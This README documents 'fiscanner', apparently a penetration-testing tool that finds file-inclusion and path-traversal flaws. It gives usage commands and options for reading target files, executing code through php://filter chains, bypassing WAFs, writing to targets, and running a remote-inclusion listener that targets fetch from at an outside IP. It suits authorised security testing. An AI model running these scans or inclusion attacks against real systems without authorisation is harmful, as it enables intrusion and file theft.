# fiscanner

**File inclusion and path traversal scanner. Parameters in, proven files out.**

```
python fiscanner.py -u https://target.com
python fiscanner.py -l targets.txt
cat targets.txt | python fiscanner.py
```

fiscanner finds every parameter a target exposes, ranks the ones that look
like they become a filename, and then proves which of them read files or
execute code.

## Install

```bash
cd fiscanner
python -m pip install -r requirements.txt
python fiscanner.py --version
```

Python 3.8+. `requests` and `urllib3` are required; `beautifulsoup4` makes
form parsing better and has a regex fallback. 

---

## Quick start

```bash
# a whole host: crawl, mine hidden parameters, rank, test
python fiscanner.py -u https://target.com

# one parameter you already suspect
python fiscanner.py -u "https://target.com/index.php?page=home" --url-only

# a saved Burp request - body, query, cookies and headers
python fiscanner.py -r request.txt

# a scope file, one target per line, scanned in order
python fiscanner.py -l scope.txt --include-subdomains --target-timeout 900

# everything, including the blind oracle, on a parameter you are sure about
python fiscanner.py -u "https://target.com/x?f=a" --url-only \
                     --technique FWCDO --deep

# remote file inclusion, with a listener the target can reach
python fiscanner.py -u https://target.com \
                     --rfi-listen 0.0.0.0:8000 --rfi-url http://1.2.3.4:8000
```

`-u`, `-l` and stdin all feed the same queue. Targets are scanned **one at a
time, in order**; parameters within a target are tested in parallel.

`Ctrl+C` ends the current target and moves to the next one. Two within two
seconds ends the run. Findings already confirmed are kept either way — they
were proven by requests that already happened.

---


## Command line

```
target
  -u, --url URL              a single target (domain or URL)
  -l, --list FILE            one target per line, queued and scanned in order
  -r, --request FILE         a raw HTTP request saved from Burp; mark points with *
  --scheme {https,http}      scheme for -r (default https)
  --include-subdomains       allow subdomains of the target in scope
  --scope-host HOST          extra in-scope host (repeatable)

discovery
  --no-crawl                 test only the URL given
  -d, --depth N              crawl depth (default 2)
  --max-urls N               crawl budget in URLs (default 200)
  --passive / --passive-only  wayback / otx / commoncrawl
  --external-tools           also use gau / waybackurls / katana if installed
  --no-mine                  skip hidden parameter mining
  --use-arjun / --use-parth  use the installed binaries and merge their results
  -w, --wordlist FILE        parameter wordlist
  --wordlist-size {none,small,medium,large}
  --headers / --test-cookies / --no-path
  --url-only                 test only the parameters in the given URL
  -p, --param NAME           test only these parameter names

testing
  --technique FWCDRO         default FWCD; R needs --rfi-listen
  --os {unix,windows}        restrict probe files to one family
  --deep                     walk the full traversal matrix
  --read PATH                also try to read this absolute path (repeatable)
  --max-params N             test only the N highest ranked parameters
  --no-impact                do not read further files after a confirmation
  --no-waf-bypass            do not retry blocked payloads in obfuscated form
  --aggressive               unlock the routes that write to the target

remote file inclusion
  --rfi-listen [HOST:PORT]   bind the listener (default 0.0.0.0:8000)
  --rfi-url URL              what the target should fetch, when it differs

transport
  -t, --threads N            workers (default 8)
  --rate N                   requests per second cap (default 12)
  --timeout / --retries / --delay / --proxy / -H / -b / --random-agent

budget
  --target-timeout SECONDS   per target, 0 = no limit
  --max-requests N           per target, 0 = no limit

output
  -o, --output FILE          report path
  -v / -vv                   scan detail / debug
  -q                         only print confirmed findings
```

Exit code is `1` when something was confirmed, `0` when nothing was, `2` on a
usage error — so `fiscanner … && notify` works in a pipeline.

---

## Architecture

```
fiscanner.py                 CLI, target queue, one report per run
fiscanner/
  scanner.py                  phase orchestration for one target
  core/
    signatures.py             the oracles: file formats, sink messages, secrets
    payloads.py               the traversal matrix, wrappers, controls, the guard
    filterchain.py            php://filter chains: read, exec, error oracle
    iconvtable.py             the 64 iconv chains, one per base64 character
    engine.py                 the confirmation gates
    findings.py               the finding model - one status, CONFIRMED
    reporter.py               console output and the HTML report
    oob.py                    the remote-inclusion listener
    targets.py                injection points and request building
    rank.py                   what to test first
    crawler.py  miner.py  passive.py  external.py  extract.py
    http.py  scope.py  waf.py  anomaly.py  config.py  log.py  colors.py
  db/                         parameter wordlists, Parth's table, WAF signatures
```

Phases, per target: reach → WAF fingerprint → crawl → archives → injection
points → hidden parameter mining → ranking → inclusion techniques (threaded)
→ remote inclusion (sequential) → error oracle (sequential) → report.

The last two are sequential on purpose. The oracle reads the response *status*
as a one-bit answer, and a concurrent worker that trips a rate limiter at the
wrong moment writes a 500 into the middle of the measurement. Remote
inclusion is sequential because "was this URL fetched?" is only unambiguous
while one URL is in flight.

---

## References
- [s0md3v/Parth](https://github.com/s0md3v/Parth) 
- [s0md3v/Arjun](https://github.com/s0md3v/Arjun) 
- [kurobeats/fimap](https://github.com/kurobeats/fimap)
- [HackTricks — File Inclusion and Path Traversal](https://hacktricks.wiki/en/pentesting-web/file-inclusion/index.html)
- [PayloadsAllTheThings — File Inclusion](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion) and [Intruders lists](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion/Intruders)
- [loknop](https://gist.github.com/loknop/b27422d355ea1fd0d90d6dbc1e278d4d)
- [synacktiv/php_filter_chain_generator](https://github.com/synacktiv/php_filter_chain_generator)
- [Synacktiv ](https://www.synacktiv.com/publications/php-filter-chains-file-read-from-error-based-oracle) and [exploit](https://github.com/synacktiv/php_filter_chains_oracle_exploit)
- [Lexfo/Ambionics — iconv, set the charset to RCE (CVE-2024-2961)](https://blog.lexfo.fr/iconv-cve-2024-2961-p1.html)
- [matan-h](https://matan-h.com/one-lfi-bypass-to-rule-them-all-using-base64/)
- [HackTricks — LFI2RCE via php filters](https://hacktricks.wiki/en/pentesting-web/file-inclusion/lfi2rce-via-php-filters.html) and [phar deserialization](https://hacktricks.wiki/en/pentesting-web/file-inclusion/phar-deserialization.html)
- [pearcmd.php gadget](https://labs.watchtowr.com/form-tools-we-need-to-talk-about-php/)
- [Orange Tsai — Apache Confusion Attacks](https://blog.orange.tw/posts/2024-08-confusion-attacks-en/)
- [Horizon3.ai ](https://horizon3.ai/attack-research/attack-blogs/from-support-ticket-to-zero-day/) 
- [RCE Security](https://www.rcesecurity.com/2025/09/when-audits-fail-four-critical-pre-auth-vulnerabilities-in-trufusion-enterprise/) 
- [sicuranext — VTENEXT 25.02](https://blog.sicuranext.com/vtenext-25-02-a-three-way-path-to-rce/)
- [wfuzz](https://github.com/xmendez/wfuzz/blob/master/wordlist/vulns/dirTraversal-nix.txt) · [SecLists Fuzzing/LFI](https://github.com/danielmiessler/SecLists/tree/master/Fuzzing/LFI)

